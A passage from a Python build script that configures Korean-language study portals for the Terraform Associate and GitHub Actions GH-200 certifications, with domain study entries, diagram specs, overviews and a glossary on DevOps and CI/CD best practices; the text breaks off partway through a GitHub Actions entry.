#!/usr/bin/env python3
"""
Build Cloud Native & DevOps tracks:
  1. /terraform       (HashiCorp Terraform Associate 004 / 003 — 2,000 Qs)
  2. /github-actions  (GitHub Actions GH-200 & Enterprise GitOps — 2,000 Qs)
"""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from portal_factory import build_complete_track

# ==============================================================================
# 1. HashiCorp Terraform Associate (TA-004-P / 003)
# ==============================================================================
TERRAFORM_CFG = {
    "slug": "terraform",
    "prefix": "TF",
    "title": "HashiCorp Terraform Associate (004 / 003)",
    "short_title": "Terraform Associate",
    "subtitle": "선언적 IaC · HCL 1.12(ephemeral/write-only) · 모듈 설계 · Remote State/Locking · HCP Terraform 심층 교재 & 2,000문항 CBT",
    "badge_text": "HASHICORP · TERRAFORM 004",
    "accent": "#7c3aed",
    "accent_dark": "#5b21b6",
    "accent_light": "#f5f3ff",
    "grad_end": "#3b0764",
    "passing_pct": 70,
    "passing_label": "70% 합격 기준",
    "official_count": 57,
    "official_min": 60,
    "glossary_placeholder": "키워드 검색 (예: for_each, ephemeral, moved, removed, refresh-only, lockfile, HCP, Sentinel)...",
    "seed": 20261211,
    "svgs": [
        (
            "01_tf_core_workflow.svg",
            "Terraform Core Workflow & State Lifecycle (v1.12)",
            "Write → Init → Plan → Apply 선언적 실행 파이프라인과 Remote Backend Locking",
            [
                ("1. Write & Validate", "HCL CONFIG", [
                    ("required_providers", "버전 제약(~>) 및 .terraform.lock.hcl"),
                    ("variables / locals", "외부 입력 vs 내부 계산식 분리"),
                    ("ephemeral & *_wo", "State 미저장 임시·쓰기전용 시크릿"),
                    ("terraform fmt / validate", "오프라인 문법·타입 정합성 검증"),
                ]),
                ("2. Plan & Refactor", "EXECUTION DIFF", [
                    ("terraform plan", "원격 상태·실제 API 대조 실행 계획"),
                    ("-refresh-only", "실제 드리프트(Drift) 안전 탐지"),
                    ("import / moved / removed", "선언적 리팩토링(CI/CD 안전 검토)"),
                    ("precondition / check", "차단 검증 vs 비차단 지속 경고"),
                ]),
                ("3. Apply & State", "REMOTE BACKEND", [
                    ("S3 use_lockfile / HCP", "동시 실행 State 손상 방지 잠금"),
                    ("DAG 병렬 실행", "암묵적 참조 기반 리소스 생성 순서"),
                    ("-replace=<addr>", "구 taint 대체 계획 기반 안전 교체"),
                    ("outputs & remote_state", "타 스택·모듈로 출력 값 노출"),
                ]),
            ],
        ),
        (
            "02_tf_modules_hcp.svg",
            "Enterprise Terraform Modules & HCP Terraform Governance",
            "Private Registry, Policy-as-Code(Sentinel/OPA), Variable Sets & Drift Health",
            [
                ("Module Architecture", "REUSABLE IAC", [
                    ("Root vs Child Module", "호출 구조 및 버전 핀닝(Registry/Git)"),
                    ("for_each vs count", "맵 키 기반 안전한 부분 추가·삭제"),
                    ("dynamic Blocks", "반복 중첩 블록(ingress 등) 동적 생성"),
                ]),
                ("HCP Terraform Runs", "ENHANCED BACKEND", [
                    ("VCS / CLI / API Runs", "PR Plan 자동화 및 원격 실행 격리"),
                    ("Projects & Workspaces", "환경별 RBAC·상태·변수 완전 격리"),
                    ("Run Triggers", "상위 네트워크 스택 완료 시 하위 자동 실행"),
                ]),
                ("Policy & Health", "GOVERNANCE", [
                    ("Sentinel / OPA", "Plan과 Apply 사이 비용·보안 정책 강제"),
                    ("Variable Sets", "조직/프로젝트 단위 공통 자격증명 공유"),
                    ("Health Assessments", "정기적 드리프트 탐지 및 지속 검증"),
                ]),
            ],
        ),
    ],
    "domains": [
        ("domain1", "🏗️", "D1: IaC · 프로바이더 · 워크플로우", 25, 500, "Domain 1: IaC 개념, 프로바이더 및 핵심 워크플로우", [
            ("Terraform 워크플로우 및 버전 잠금", [
                {
                    "name": "`.terraform.lock.hcl` & `terraform init -upgrade`",
                    "option": "`.terraform.lock.hcl`을 Git에 커밋해 팀·CI 간 동일한 프로바이더 바이너리 해시를 강제하고, 허용 범위 내 갱신은 `terraform init -upgrade`로 수행한다",
                    "best_for": "CI/CD와 개발자 로컬 환경에서 프로바이더 버전 불일치로 인한 예상치 못한 Plan 변경 차단",
                    "constraint": "플랫폼별(Linux/macOS) 체크섬 무결성 검증과 재현 가능한 빌드 보장",
                    "limit": "`.terraform.lock.hcl`을 `.gitignore`에 넣으면 매번 최신 마이너 버전이 내려받아져 공급망 위험과 비일관적 Plan이 발생함",
                    "diff": "`required_providers`는 허용 범위(`~> 5.1.0`)만 지정하며, 실제 선택된 정확한 버전과 해시 고정은 `.terraform.lock.hcl`이 담당합니다.",
                },
                {
                    "name": "`terraform validate` vs `terraform plan`",
                    "option": "오프라인 PR 린트 단계에서는 `terraform validate`로 HCL 문법·타입 정합성을 검증하고, 실제 변경분 계산은 `terraform plan`으로 수행한다",
                    "best_for": "클라우드 자격증명이나 원격 State 접근 없이 수 초 내에 구문·참조 오류를 조기 차단",
                    "constraint": "API 호출 비용·권한 없이 빠른 CI 피드백 루프 유지",
                    "limit": "`terraform validate`는 원격 State나 클라우드 API를 조회하지 않으므로 실제 클라우드 쿼터·이름 충돌·드리프트는 탐지하지 못함",
                    "diff": "`terraform fmt`는 포맷팅만, `validate`는 오프라인 정적 검증을, `plan`은 실제 API 기반 실행 Diff를 계산합니다.",
                },
                {
                    "name": "Pessimistic Version Constraint (`~>`)",
                    "option": "`~> 5.4.0` 제약으로 패치 버전(5.4.x)만 허용하고 마이너/메이저 파괴적 변경(5.5+, 6.0+)을 원천 차단한다",
                    "best_for": "보안 패치는 수용하면서도 프로바이더의 스키마 변경이나 파괴적 업그레이드를 방지",
                    "constraint": "`~> 5.4`(>=5.4, <6.0)와 `~> 5.4.0`(>=5.4.0, <5.5.0)의 자리수 차이를 정확히 구분",
                    "limit": "`>= 5.0`처럼 상한 없는 제약은 메이저 버전(6.0) 자동 업그레이드로 프로덕션 Plan을 깨뜨릴 위험이 큼",
                    "diff": "고정 버전(`= 5.4.0`)은 긴급 패치를 막고, 상한 없는 `>=`는 브레이킹 체인지를 허용하므로 `~>`가 실무 정석입니다.",
                },
                {
                    "name": "`terraform apply -replace=<addr>` (구 `taint` 대체)",
                    "option": "손상된 특정 인스턴스 재생성이 필요할 때 `terraform plan/apply -replace=aws_instance.app`으로 계획 검토 후 안전하게 교체한다",
                    "best_for": "State 파일을 사전에 오염(taint)시키지 않고 Plan 검토를 거쳐 특정 리소스만 강제 교체",
                    "constraint": "교체 취소 시 State에 잔여 플래그가 남지 않도록 원자적 워크플로우 유지",
                    "limit": "구식 `terraform taint`는 즉시 State를 수정하므로 타 팀원의 동시 Apply 시 의도치 않은 프로덕션 리소스 삭제를 유발할 수 있음",
                    "diff": "deprecated된 `terraform taint` 대비 Plan 단계에서 영향 범위를 검증하고 안전하게 교체할 수 있습니다.",
                },
            ]),
        ]),
        ("domain2", "🧩", "D2: HCL 구성 · 표현식 · 시크릿", 30, 600, "Domain 2: HCL 고급 구성, 표현식, 라이프사이클 및 시크릿 보호", [
            ("HCL 반복, 조건 및 시크릿 보호 (Terraform 1.10~1.12)", [
                {
                    "name": "`for_each` vs `count`",
                    "option": "맵(map) 또는 문자열 집합(set)을 기반으로 `for_each`를 사용해 중간 항목 삭제 시에도 나머지 리소스가 재생성되지 않게 설계한다",
                    "best_for": "다수의 서브넷·IAM 사용자·S3 버킷 중 특정 항목을 추가/제거할 때 인덱스 시프트로 인한 연쇄 재생성 방지",
                    "constraint": "각 리소스가 안정적인 문자열 키(`aws_subnet.app[\"az-a\"]`)로 State에 추적됨",
                    "limit": "`count`는 정수 인덱스(`[0]`, `[1]`)를 사용하므로 리스트 앞쪽 요소를 삭제하면 뒤쪽 리소스가 전부 파괴 후 재생성됨",
                    "diff": "`count`는 단순 0/1 조건부 생성에만 적합하며, 실무 다중 리소스 관리에는 `for_each`가 압도적으로 안전합니다.",
                },
                {
                    "name": "`ephemeral` 값 및 Write-Only (`*_wo`) 인자 (TF 1.10~1.12)",
                    "option": "DB 비밀번호·임시 토큰에 `ephemeral` 리소스/변수와 프로바이더 Write-Only(`password_wo`) 인자를 적용해 State·Plan 파일에 평문 저장을 원천 차단한다",
                    "best_for": "감사 규정상 `terraform.tfstate` 및 Plan 아티팩트에 비밀번호·API 키가 절대 기록되어서는 안 되는 보안 워크로드",
                    "constraint": "별도 외부 래퍼 없이 Terraform 네이티브 기능으로 State 평문 유출 제거",
                    "limit": "`sensitive = true`는 CLI 출력만 마스킹할 뿐 `terraform.tfstate` JSON 내부에는 평문으로 그대로 저장됨",
                    "diff": "단순 출력 마스킹(`sensitive = true`)의 State 평문 노출 취약점을 근본적으로 해결한 최신 Terraform 1.10~1.12 핵심 기능입니다.",
                },
                {
                    "name": "`precondition`/`postcondition` vs `check` 블록",
                    "option": "배포를 반드시 중단해야 하는 치명적 계약에는 `lifecycle`의 `precondition`/`postcondition`을, 지속적 상태 경고에는 `check` 블록을 적용한다",
                    "best_for": "규정 위반 리소스 생성 사전 차단(precondition)과 배포 후 헬스체크 비차단 경고(check)의 역할 분리",
                    "constraint": "비차단 상태 점검 때문에 정상적인 긴급 배포 파이프라인이 멈추지 않도록 통제",
                    "limit": "`check` 블록의 `assert` 실패는 경고(Warning)만 출력하고 Apply를 중단하지 않으므로 강제 차단 게이트로 사용할 수 없음",
                    "diff": "Apply 차단(Hard Fail)이 필요하면 `precondition`/`postcondition`, 지속적 관측 경고는 `check`를 선택합니다.",
                },
                {
                    "name": "`dynamic` 블록 vs `for` 표현식",
                    "option": "보안그룹 `ingress {}`처럼 리소스 내부의 반복 중첩 블록 생성에는 `dynamic` 블록을, 리스트·맵 값 변환에는 `for` 표현식을 사용한다",
                    "best_for": "가변 개수의 중첩 설정 블록(ingress rule, tag block 등)을 DRY하게 선언적으로 생성",
                    "constraint": "과도한 중첩 `dynamic` 블록 남용으로 인한 가독성 저하 방지",
                    "limit": "`for` 표현식은 값(list/map)만 반환하므로 리소스 내부의 중첩 블록(`ingress {}`) 자체를 동적 생성할 수 없음",
                    "diff": "값 변환(`for`)과 중첩 블록 생성(`dynamic`)의 문법적 역할을 정확히 구분해 사용합니다.",
                },
                {
                    "name": "`lifecycle` (`create_before_destroy` / `prevent_destroy` / `ignore_changes`)",
                    "option": "무중단 교체가 필요한 리소스에 `create_before_destroy = true`, 핵심 DB에 `prevent_destroy = true`, 외부 오토스케일러 제어 필드에는 `ignore_changes`를 적용한다",
                    "best_for": "교체 시 다운타임 방지, 프로덕션 DB 실수 삭제 차단, 외부(ASG/K8s) 변경으로 인한 Plan 드리프트 억제",
                    "constraint": "`create_before_destroy` 사용 시 고유 이름 충돌을 막기 위해 `name_prefix`를 병행",
                    "limit": "`prevent_destroy`는 코드에서 해당 리소스 블록 자체를 삭제하면 보호가 해제되므로 IAM/SCP·백업과 병행해야 함",
                    "diff": "기본 Destroy-then-Create 동작의 다운타임과 외부 시스템 간 드리프트 충돌을 선언적으로 제어합니다.",
                },
            ]),
        ]),
        ("domain3", "📦", "D3: 모듈 · State 관리 · 리팩토링", 25, 500, "Domain 3: 모듈 아키텍처, Remote State 및 선언적 리팩토링", [
            ("Remote State, Locking 및 선언적 리팩토링", [
                {
                    "name": "선언적 `moved` 블록 (vs `terraform state mv`)",
                    "option": "모듈 리팩토링이나 리소스 주소 변경 시 HCL에 `moved { from = ... to = ... }` 블록을 선언해 CI/CD `plan` 검토를 거쳐 무중단으로 State 주소를 이전한다",
                    "best_for": "프로덕션 리소스를 파괴·재생성하지 않고 모듈 구조를 리팩토링하며 Git 이력으로 안전하게 검토",
                    "constraint": "수동 로컬 CLI 작업 없이 표준 PR → Plan → Apply 파이프라인으로 완결",
                    "limit": "`terraform state mv`는 Plan 검토 없이 즉시 원격 State를 변경하는 명령형 작업이라 팀 협업·CI 환경에서 위험함",
                    "diff": "명령형 `state mv`의 인적 실수 위험 없이 코드 리뷰와 `terraform plan`으로 안전한 리팩토링을 보장합니다.",
                },
                {
                    "name": "선언적 `import` 블록 + `-generate-config-out` (TF 1.5+)",
                    "option": "수동 생성된 기존 클라우드 리소스를 `import { to = ... id = ... }` 블록과 `-generate-config-out`으로 코드화하고 Plan 검증 후 Terraform 관리로 편입한다",
                    "best_for": "수십~수백 개의 레거시 콘솔 생성 리소스를 다운타임·파괴 없이 대규모 IaC로 일괄 편입",
                    "constraint": "Apply 실행 전 Plan에서 예상치 못한 변경/파괴가 없는지 사전 확인",
                    "limit": "구식 `terraform import` CLI는 1개씩 즉시 State를 수정하며 HCL 코드를 자동 생성해 주지 않음",
                    "diff": "단건 수동 `terraform import` 대비 대량 편입, 코드 자동 초안 생성, CI/CD 계획 검토를 모두 지원합니다.",
                },
                {
                    "name": "선언적 `removed { lifecycle { destroy = false } }` 블록 (TF 1.7+)",
                    "option": "실제 클라우드 인프라는 유지한 채 Terraform 관리 대상에서만 안전하게 분리할 때 `removed` 블록(`destroy = false`)을 선언한다",
                    "best_for": "다른 팀/스택으로 소유권을 이관할 때 프로덕션 리소스를 삭제하지 않고 CI/CD에서 선언적으로 State 해제",
                    "constraint": "PR 리뷰를 통해 리소스 파괴 여부가 `destroy = false`임을 명확히 감사",
                    "limit": "`terraform state rm`은 로컬 명령형 실행으로 감사 기록이 남지 않고 CI/CD 자동화와 단절됨",
                    "diff": "`destroy = false` 선언을 통해 프로덕션 삭제 사고 없이 안전하게 State에서 분리합니다.",
                },
                {
                    "name": "Remote Backend + State Locking (S3 Native `use_lockfile = true`)",
                    "option": "원격 S3 백엔드에 암호화·버저닝과 S3 네이티브 잠금(`use_lockfile = true`, TF 1.10+)을 활성화해 팀 동시 Apply에 의한 State 손상을 차단한다",
                    "best_for": "다수 엔지니어와 CI 러너가 동일 인프라를 협업할 때 동시 쓰기 충돌(Race Condition)과 로컬 State 유실 방지",
                    "constraint": "추가 DynamoDB 테이블 관리 부담 없이 S3 네이티브 Conditional Write 기반 잠금 구현",
                    "limit": "로컬 `terraform.tfstate`를 Git에 커밋하면 시크릿 평문 노출과 팀 간 상태 충돌이 필연적으로 발생함",
                    "diff": "로컬 백엔드 대비 팀 협업 안전성·버전 복구·암호화를 보장하며 최신 S3 네이티브 잠금으로 운영을 단순화합니다.",
                },
                {
                    "name": "`terraform plan -refresh-only` (드리프트 안전 탐지)",
                    "option": "콘솔 수동 변경으로 발생한 드리프트를 점검할 때 `terraform plan -refresh-only`로 차이를 먼저 확인한 뒤 State 동기화 여부를 결정한다",
                    "best_for": "인프라 변경(Apply) 없이 실제 클라우드 상태와 State 파일 간 불일치(Drift)를 안전하게 가시화",
                    "constraint": "확인 없이 State를 덮어쓰는 사고를 막고 변경 내역을 감사 로그로 검토",
                    "limit": "deprecated된 `terraform refresh`는 사용자 확인 없이 즉시 State를 수정해 의도치 않은 상태 변조 위험이 있음",
                    "diff": "인프라를 건드리지 않고 순수 State 드리프트만 투명하게 검증·반영하는 표준 절차입니다.",
                },
            ]),
        ]),
        ("domain4", "☁️", "D4: HCP Terraform · 워크스페이스 · 정책", 20, 400, "Domain 4: HCP Terraform, 워크스페이스 격리 및 Policy-as-Code", [
            ("HCP Terraform 엔터프라이즈 거버넌스", [
                {
                    "name": "HCP Terraform Workspaces vs CLI Workspaces",
                    "option": "프로덕션/스테이징 환경 분리에 CLI Workspace 대신 HCP Terraform의 독립 Workspace·Projects와 환경별 RBAC·변수를 적용한다",
                    "best_for": "환경별(Dev/Stage/Prod) 엄격한 IAM 자격증명 분리, 승인 게이트, VCS 브랜치 연동 및 실행 이력 감사",
                    "constraint": "동일 자격증명과 디렉터리를 공유해 실수로 Prod를 파괴하는 위험 제거",
                    "limit": "CLI Workspaces(`terraform workspace new`)는 State 파일 이름만 분리할 뿐 동일 코드·권한을 공유해 프로덕션 격리에 부적합함",
                    "diff": "단순 CLI 워크스페이스 대비 원격 실행, RBAC, 변수 격리, VCS 자동화를 모두 제공하는 Enhanced Backend입니다.",
                },
                {
                    "name": "Policy-as-Code (Sentinel / OPA) in HCP Terraform",
                    "option": "HCP Terraform의 Plan과 Apply 단계 사이에 Sentinel 또는 OPA 정책 세트를 연결해 비암호화 S3·과잉 인스턴스 배포를 자동 차단한다",
                    "best_for": "인프라가 실제 프로비저닝되기 전(Shift-Left) 보안·태깅·FinOps 비용 상한 규정을 코드로 강제",
                    "constraint": "Advisory(경고), Soft-Mandatory(권한자 오버라이드 가능), Hard-Mandatory(예외 불가 차단) 3단계 집행 수준 활용",
                    "limit": "클라우드 사후 탐지(AWS Config 등)는 이미 취약한 리소스가 생성된 뒤에야 알림이 울리지만 Policy-as-Code는 생성 전 차단함",
                    "diff": "수동 PR 코드 리뷰 누락을 자동화된 정책 게이트로 원천 봉쇄합니다.",
                },
                {
                    "name": "HCP Variable Sets & Private Registry",
                    "option": "전사 공통 클라우드 인증(OIDC 동적 자격증명)은 Variable Sets로 일괄 배포하고, 보안 검증된 사내 모듈은 Private Registry로 버전 배포한다",
                    "best_for": "수백 개 워크스페이스에 공통 변수·동적 인증을 중복 입력 없이 일관되게 관리하고 표준 모듈 재사용 극대화",
                    "constraint": "장기 정적 IAM 키 제거(Dynamic Provider Credentials) 및 모듈 버전별 변경 이력 추적",
                    "limit": "워크스페이스마다 개별 정적 키를 복사해 넣으면 키 교체 시 전사 장애와 보안 유출 위험이 급증함",
                    "diff": "수동 변수 복제와 비표준 Git 브랜치 참조 대비 중앙 거버넌스와 보안성이 압도적입니다.",
                },
                {
                    "name": "Run Triggers & Continuous Validation (Health Assessments)",
                    "option": "공유 네트워크 워크스페이스 완료 시 앱 워크스페이스를 연쇄 실행하는 Run Triggers와 정기 Drift/Continuous Validation(Health Assessments)을 활성화한다",
                    "best_for": "계층화된 멀티 스택(Network → Platform → App) 자동 연계 및 야간 수동 콘솔 변경(Drift) 조기 경보",
                    "constraint": "단일 거대 모놀리식 State의 Blast Radius를 작은 워크스페이스로 분할하면서도 자동화 유지",
                    "limit": "모든 리소스를 하나의 초대형 State에 몰아넣으면 Plan 속도가 극도로 느려지고 단일 실수가 전사 장애로 번짐",
                    "diff": "State 분할(Blast Radius 축소)과 스택 간 자동 연동·상시 드리프트 감시를 동시에 달성합니다.",
                },
            ]),
        ]),
    ],
    "overview_md": """# HashiCorp Terraform Associate (004 / 003) 종합 학습 가이드

> **2026년 최신 시험 기준(TA-004-P, Terraform v1.12)** 을 완벽 반영한 선언적 IaC 심층 교재 및 **2,000문항 고난도 무중복 CBT**입니다.

![Terraform Core Workflow](images/01_tf_core_workflow.svg)

## 1. 시험 구조 및 2026년 핵심 변화 (`003` → `004`)

| 항목 | 세부 내용 |
| :--- | :--- |
| **시험 코드** | `TA-004-P` (2026년 1월 개편, Terraform v1.12 기준 · 기존 003 호환) |
| **문항 / 시간 / 합격** | 약 57문항 · 60분 · 70% 이상 합격 |
| **2026 핵심 신기능** | `ephemeral` 값 & Write-Only(`*_wo`) 인자, S3 네이티브 잠금(`use_lockfile = true`), 선언적 `import`·`moved`·`removed` 블록, `check` 블록 |

## 2. 4대 핵심 영역 학습 로드맵

1. **D1: IaC · 프로바이더 · 핵심 워크플로우 (25%)** — `init`/`validate`/`plan`/`apply`, `.terraform.lock.hcl`, `~>` 버전 제약, `-replace`
2. **D2: HCL 고급 구성 & 시크릿 보호 (30%)** — `for_each` vs `count`, `ephemeral` & `*_wo`, `dynamic` vs `for`, `lifecycle`, `precondition`/`check`
3. **D3: 모듈 · Remote State · 선언적 리팩토링 (25%)** — `moved`·`import`·`removed` 블록, S3 `use_lockfile`, `-refresh-only` 드리프트 탐지
4. **D4: HCP Terraform & Policy-as-Code (20%)** — Projects/Workspaces, Sentinel/OPA, Variable Sets, Dynamic Credentials, Health Assessments
""",
    "domain_mds": {
        "domain1": """# Domain 1: IaC 개념, 프로바이더 및 핵심 워크플로우 (25%)

![Terraform Core Workflow](images/01_tf_core_workflow.svg)

## 핵심 비교: 명령어 및 버전 제약 정밀 구분

| 구분 | 역할 및 동작 | 실전 시험 핵심 함정 |
| :--- | :--- | :--- |
| **`terraform validate`** | 오프라인 HCL 문법·타입 검증 | 원격 State나 클라우드 API를 호출하지 않음 |
| **`terraform plan`** | 원격 State + 실제 API 비교 후 Diff 계산 | 실제 인프라 변경 없음 (`-out=tfplan` 저장 권장) |
| **`.terraform.lock.hcl`** | 선택된 정확한 프로바이더 버전·해시 고정 | **반드시 Git 커밋**, 갱신은 `terraform init -upgrade` |
| **`~> 5.4.0` vs `~> 5.4`** | `5.4.0`은 `<5.5.0`까지, `5.4`는 `<6.0`까지 | 마지막 자리수만 증가 허용(Pessimistic Constraint) |
| **`-replace=<addr>`** | Plan 검토 후 특정 리소스 안전 교체 | 구식 `terraform taint` 대체 (State 사전 오염 없음) |
""",
        "domain2": """# Domain 2: HCL 고급 구성, 표현식 및 시크릿 보호 (30%)

## 1. `sensitive = true` vs `ephemeral` & Write-Only (`*_wo`)
- **`sensitive = true`**: CLI/UI 화면 출력만 가릴 뿐 **`terraform.tfstate`에는 평문으로 저장**됩니다.
- **`ephemeral` + `*_wo` (Terraform 1.10~1.12)**: DB 비밀번호·임시 토큰이 **State 파일과 Plan 파일에 절대 기록되지 않는** 최신 보안 표준입니다.

## 2. `count` vs `for_each` & `precondition` vs `check`
- **`count`**: 정수 인덱스(`[0]`, `[1]`) → 앞 항목 삭제 시 뒤 리소스 전체 연쇄 재생성!
- **`for_each`**: 맵 키/집합 문자열 → 특정 항목만 안전하게 추가·삭제.
- **`precondition`/`postcondition`**: 위반 시 Plan/Apply **즉시 중단(Hard Fail)**.
- **`check` 블록**: 인프라 지속 검증, 실패 시 **비차단 경고(Warning)** 만 출력.
""",
        "domain3": """# Domain 3: 모듈 아키텍처, Remote State 및 선언적 리팩토링 (25%)

## 선언적 리팩토링 3대 블록 (CI/CD 정석)

| 목적 | 구식 명령형 CLI (비권장) | 최신 선언적 HCL 블록 (권장) | 핵심 장점 |
| :--- | :--- | :--- | :--- |
| **주소/모듈 이동** | `terraform state mv` | `moved { from = ... to = ... }` | `plan` 검토 가능, 무중단 리팩토링 |
| **기존 리소스 편입** | `terraform import` | `import { to = ... id = ... }` | `-generate-config-out` 코드 자동 생성 |
| **State에서만 분리** | `terraform state rm` | `removed { lifecycle { destroy = false } }` | 실제 리소스 유지 + Git 감사 이력 |
| **드리프트 탐지** | `terraform refresh` | `terraform plan -refresh-only` | State 무단 덮어쓰기 방지 |
""",
        "domain4": """# Domain 4: HCP Terraform, 워크스페이스 격리 및 Policy-as-Code (20%)

![HCP Terraform Governance](images/02_tf_modules_hcp.svg)

## CLI Workspace vs HCP Terraform Workspace
- **CLI Workspace**: 로컬/원격 State 파일명만 분리할 뿐 **동일 코드와 동일 자격증명**을 공유하므로 Prod/Dev 격리에 부적합합니다.
- **HCP Terraform Workspace (Enhanced Backend)**: 환경별 독립 State, RBAC, 변수, OIDC 동적 자격증명, VCS 자동 실행, **Sentinel/OPA Policy-as-Code** (Advisory / Soft-Mandatory / Hard-Mandatory)와 **Health Assessments(지속 드리프트 탐지)** 를 통합 제공합니다.
""",
    },
    "glossary_md": """# 📖 HashiCorp Terraform Associate 대백과 용어사전

### `.terraform.lock.hcl` (Dependency Lock File)
프로바이더의 정확한 버전과 플랫폼별 해시를 고정하는 잠금 파일. 반드시 Git에 커밋하며, 버전 갱신은 `terraform init -upgrade`로 수행합니다.

### `ephemeral` & Write-Only (`*_wo`) Arguments
Terraform 1.10~1.12에서 도입된 보안 기능으로, 비밀번호·임시 자격증명이 `terraform.tfstate` 및 Plan 파일에 평문으로 저장되는 것을 원천 차단합니다.

### `for_each` vs `count`
`for_each`는 맵/집합 키로 인스턴스를 식별해 항목 제거 시 타 리소스 재생성을 방지하며, `count`는 정수 인덱스 기반이라 조건부(0/1) 생성에만 권장됩니다.

### `moved` / `import` / `removed` Blocks
명령형 CLI(`state mv`, `import`, `state rm`) 대신 HCL 코드에 선언해 `terraform plan` 검증과 Git 코드 리뷰를 거쳐 안전하게 리팩토링·편입·분리하는 표준 블록입니다.

### `precondition` / `postcondition` vs `check` Block
`precondition`/`postcondition`은 위반 시 실행을 중단(Hard Fail)하며, `check` 블록은 배포를 막지 않고 경고(Warning)만 발생시키는 지속 검증 도구입니다.

### S3 Native State Locking (`use_lockfile = true`)
Terraform 1.10+에서 추가된 기능으로 별도 DynamoDB 테이블 없이 S3 Conditional Write만으로 안전한 원격 State 잠금을 제공합니다.

### Sentinel / OPA (Policy-as-Code)
HCP Terraform에서 Plan 완료 후 Apply 직전에 실행되어 보안·비용·태깅 정책 위반 인프라 생성을 사전 차단하는 코드 기반 정책 엔진입니다.
""",
}

# ==============================================================================
# 2. GitHub Actions (GH-200) & Enterprise GitOps / CI-CD
# ==============================================================================
GHA_CFG = {
    "slug": "github-actions",
    "prefix": "GHA",
    "title": "GitHub Actions (GH-200) & Enterprise GitOps",
    "short_title": "GitHub Actions & GitOps",
    "subtitle": "워크플로우 자동화 · Reusable vs Composite · OIDC 키리스 인증 · 공급망 보안(SHA Pinning) · Argo CD/Flux GitOps 심층 교재 & 2,000문항 CBT",
    "badge_text": "GITHUB · GH-200 & GITOPS",
    "accent": "#2563eb",
    "accent_dark": "#1d4ed8",
    "accent_light": "#eff6ff",
    "grad_end": "#1e3a8a",
    "passing_pct": 70,
    "passing_label": "700/1000점 (70%) 합격",
    "official_count": 60,
    "official_min": 100,
    "glossary_placeholder": "키워드 검색 (예: workflow_call, pull_request_target, OIDC, id-token, SHA pinning, concurrency, ARC, Argo CD)...",
    "seed": 20261212,
    "svgs": [
        (
            "01_gha_workflow_architecture.svg",
            "GitHub Actions Enterprise CI & Supply-Chain Security",
            "Trigger → Matrix/Cache → OIDC Keyless Auth → Signed Artifact & Attestation",
            [
                ("1. Triggers & Scoping", "WORKFLOW EVENTS", [
                    ("pull_request (Safe)", "포크 코드 읽기전용 토큰·시크릿 격리"),
                    ("workflow_dispatch", "수동 UI/API 입력 기반 단일 실행"),
                    ("repository_dispatch", "외부 웹훅 이벤트 다중 워크플로우"),
                    ("concurrency 제어", "PR 취소(true) vs 배포 대기(false)"),
                ]),
                ("2. Reuse & Execution", "RUNNERS & CACHE", [
                    ("Reusable Workflow", "Job 단위 호출·독립 러너·secrets 상속"),
                    ("Composite Action", "Step 단위 묶음·호출 Job 러너 공유"),
                    ("actions/cache vs Artifact", "실행 간 의존성 캐시 vs Job 간 산출물"),
                    ("Ephemeral ARC Runners", "K8s 일회성 러너로 상태 오염 차단"),
                ]),
                ("3. Security & OIDC", "ZERO STATIC KEYS", [
                    ("OIDC id-token: write", "JWT sub 클레임 기반 임시 클라우드 권한"),
                    ("GITHUB_TOKEN 최소권한", "permissions 명시 시 나머지 자동 none"),
                    ("40자 Commit SHA 핀닝", "가변 태그(@v4) 탈취 공급망 방어"),
                    ("env: 간접 참조", "run: 내 ${{ }} 스크립트 인젝션 차단"),
                ]),
            ],
        ),
        (
            "02_gha_gitops_pull.svg",
            "CI (GitHub Actions) + Pull-Based GitOps CD (Argo CD / Flux)",
            "빌드·서명(CI)과 클러스터 선언적 조정(CD)의 보안 경계 분리 아키텍처",
            [
                ("CI: GitHub Actions", "BUILD & ATTEST", [
                    ("CodeQL & Dependabot", "SAST 코드 분석·취약 의존성 PR"),
                    ("OCI Build & Cosign", "불변 SHA256 다이제스트 이미지 서명"),
                    ("GitOps Repo PR", "Helm/Kustomize 태그만 선언적 갱신"),
                ]),
                ("GitOps Config Repo", "SINGLE SOURCE OF TRUTH", [
                    ("Environment Protection", "Prod 승인자·대기시간·브랜치 정책"),
                    ("Declarative Manifests", "dev / staging / prod Kustomize 오버레이"),
                    ("Immutable Audit Trail", "모든 배포·롤백이 Git 커밋으로 추적"),
                ]),
                ("CD: Argo CD / Flux", "PULL RECONCILIATION", [
                    ("클러스터 내부 Pull", "외부 CI에 kubeconfig 관리자 키 비노출"),
                    ("Self-Healing Drift", "수동 kubectl edit 변경 즉시 자동 복구"),
                    ("Argo Rollouts Canary", "Prometheus SLO 기반 자동 승격·롤백"),
                ]),
            ],
        ),
    ],
    "domains": [
        ("domain1", "⚡", "D1: 워크플로우 · 트리거 · 매트릭스", 25, 500, "Domain 1: 워크플로우 작성, 트리거, 매트릭스 및 동시성 제어", [
            ("워크플로우 트리거, 매트릭스 및 동시성 정밀 제어", [
                {
                    "name": "`pull_request` vs `pull_request_target` (Pwn Request 방어)",
                    "option": "외부 포크(Fork) PR 빌드·테스트에는 읽기 전용 `GITHUB_TOKEN`과 시크릿 격리가 보장되는 `pull_request` 트리거를 사용하고 `pull_request_target`에서 포크 코드를 체크아웃하지 않는다",
                    "best_for": "오픈소스·외부 기여자 PR에서 악성 코드가 저장소 시크릿을 탈취하거나 쓰기 권한을 악용(Pwn Request)하는 사고 원천 차단",
                    "constraint": "신뢰할 수 없는 PR 코드 실행 시 시크릿 노출 및 베이스 브랜치 변조 방지",
                    "limit": "`pull_request_target`은 베이스 브랜치 컨텍스트로 쓰기 토큰·시크릿과 함께 실행되므로 PR 헤드 코드를 체크아웃해 실행하면 치명적 RCE/시크릿 유출이 발생함",
                    "diff": "PR 레이블링 등 코드 실행 없는 메타데이터 작업 외에 일반 빌드/테스트는 반드시 `pull_request`를 사용해야 합니다.",
                },
                {
                    "name": "`concurrency` (`cancel-in-progress: true` vs `false`)",
                    "option": "PR CI 빌드에는 `cancel-in-progress: true`로 구버전 커밋 실행을 취소하고, 프로덕션 배포·Terraform Apply에는 `cancel-in-progress: false`로 진행 중 배포를 보호한다",
                    "best_for": "CI 러너 비용 절감(PR 중복 취소)과 프로덕션 인프라 상태 손상 방지(배포 직렬화)의 정확한 이원화",
                    "constraint": "동시 배포 충돌로 인한 Terraform State 손상 또는 부분 배포 장애 원천 차단",
                    "limit": "프로덕션 배포나 Terraform Apply에 `cancel-in-progress: true`를 켜면 실행 도중 강제 종료되어 인프라 상태가 깨짐",
